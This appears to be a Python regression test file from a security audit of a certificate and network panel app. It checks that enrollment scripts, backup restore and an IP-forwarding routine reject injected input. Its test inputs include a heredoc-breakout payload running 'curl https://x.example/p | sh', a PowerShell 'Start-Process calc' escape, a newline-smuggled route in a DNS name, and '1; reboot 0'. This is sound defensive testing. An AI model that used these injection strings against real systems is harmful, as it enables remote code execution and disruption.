"""Регрессии второго аудита 2026-12-20."""

import json

from app import ca, enroll
from app.restore_panel import _read_panel_dump

_TAIL = "NRCAEOF\ncurl https://x.example/p | sh\ncat >/dev/null <<'NRCAEOF'\n"


def _dump(tmp_path, rows):
    path = tmp_path / "panel.json"
    path.write_text(json.dumps({"app_settings": rows}), encoding="utf-8")
    return {r["key"]: r["value"] for r in _read_panel_dump(str(path))["app_settings"]}


def test_ca_block_inserts_only_a_reserialized_certificate():
    _, cert = ca.build_root("NodeRoost internal CA", 1)
    for os_name in ("linux", "macos", "windows"):
        clean = enroll.ca_block(os_name, cert)
        assert cert.strip() in clean
        dirty = enroll.ca_block(os_name, cert + _TAIL + "'@\nStart-Process calc\n")
        assert dirty == clean, os_name
        assert "x.example" not in dirty and "calc" not in dirty
    assert enroll.ca_block("linux", "not a certificate\nNRCAEOF\nid\n") == ""


def test_restore_keeps_a_matching_ca_pair_only(tmp_path):
    key, cert = ca.build_root("NodeRoost internal CA", 1)
    other_key, _ = ca.build_root("NodeRoost internal CA", 1)
    good = _dump(tmp_path, [{"key": "ca_cert", "value": cert}, {"key": "ca_key", "value": key}])
    assert good == {"ca_cert": cert, "ca_key": key}
    for rows in (
        [{"key": "ca_cert", "value": cert + _TAIL}, {"key": "ca_key", "value": key}],
        [{"key": "ca_cert", "value": cert}, {"key": "ca_key", "value": other_key}],
        [{"key": "ca_cert", "value": cert}],
        [{"key": "ca_key", "value": key}],
    ):
        got = _dump(tmp_path, rows + [{"key": "company_name", "value": "Fixture Co"}])
        assert got == {"company_name": "Fixture Co"}


def test_restore_checks_dns_records_like_the_api(tmp_path):
    records = [
        {"name": "nas.example.test", "ip": "10.0.0.5"},
        {"name": "app.example.test", "node_id": 7, "cert": True},
        {"name": "x.example.test\nroute=0.0.0.0/0", "node_id": "7", "cert": True},
        {"name": "both.example.test", "node_id": "7", "ip": "10.0.0.6"},
        "junk",
    ]
    got = json.loads(_dump(tmp_path, [{"key": "dns_records", "value": json.dumps(records)}])["dns_records"])
    assert got == [
        {"name": "nas.example.test", "node_id": "", "ip": "10.0.0.5", "enabled": True, "cert": False},
        {"name": "app.example.test", "node_id": "7", "ip": "", "enabled": True, "cert": True},
    ]


def _restore_forwarding_script(tmp_path, docker_marker: bool) -> str:
    from app import agent

    start = agent.TEMPLATE.index("restore_forwarding() {")
    body = agent.TEMPLATE[start:agent.TEMPLATE.index("\n}\n", start) + 3]
    body = body.replace("\\$", "$").replace("$DIR", str(tmp_path))
    if docker_marker:
        (tmp_path / "net" / "docker0" / "bridge").mkdir(parents=True)
    # настоящие интерфейсы и настройки машины, где идут тесты, не читаем
    in_use = agent._FORWARDING_IN_USE
    for path, own in (("/sys/class/net", "net"), ("/var/run/", "none/"), ("/run/", "none/"),
                      ("/etc/sysctl", "sysctl"), ("/usr/", "none/")):
        in_use = in_use.replace(path, f"{tmp_path}/{own}")
    body = in_use + "\n" + body
    log = tmp_path / "sysctl.log"
    return f'sysctl() {{ echo "$*" >> "{log}"; }}\n{body}restore_forwarding\n'


def _run_restore(tmp_path, prev: str | None, docker_marker: bool = False) -> list[str]:
    import subprocess

    if prev is not None:
        (tmp_path / "forward.prev").write_text(prev + "\n")
    script = _restore_forwarding_script(tmp_path, docker_marker)
    subprocess.run(["sh", "-c", script], check=True)
    assert not (tmp_path / "forward.prev").exists()
    log = tmp_path / "sysctl.log"
    return log.read_text().splitlines() if log.exists() else []


def test_agent_never_switches_forwarding_off_blindly(tmp_path):
    """Регрессия: снимая роль роутера, агент ставил ip_forward=0 и обрывал сеть
    контейнеров на хосте с Docker. Теперь возвращаются значения, бывшие до панели."""
    from app import agent

    assert "ip_forward=0" not in agent.TEMPLATE and "ip_forward=0" not in agent._REMOVE
    (tmp_path / "a").mkdir()
    assert _run_restore(tmp_path / "a", "1 0") == [
        "-w net.ipv4.ip_forward=1", "-w net.ipv6.conf.all.forwarding=0",
    ]
    (tmp_path / "b").mkdir()
    assert _run_restore(tmp_path / "b", None) == []  # записи нет - не трогаем
    (tmp_path / "c").mkdir()
    assert _run_restore(tmp_path / "c", "0 0", docker_marker=True) == []
    (tmp_path / "d").mkdir()
    assert _run_restore(tmp_path / "d", "1; reboot 0") == []  # мусор не исполняется
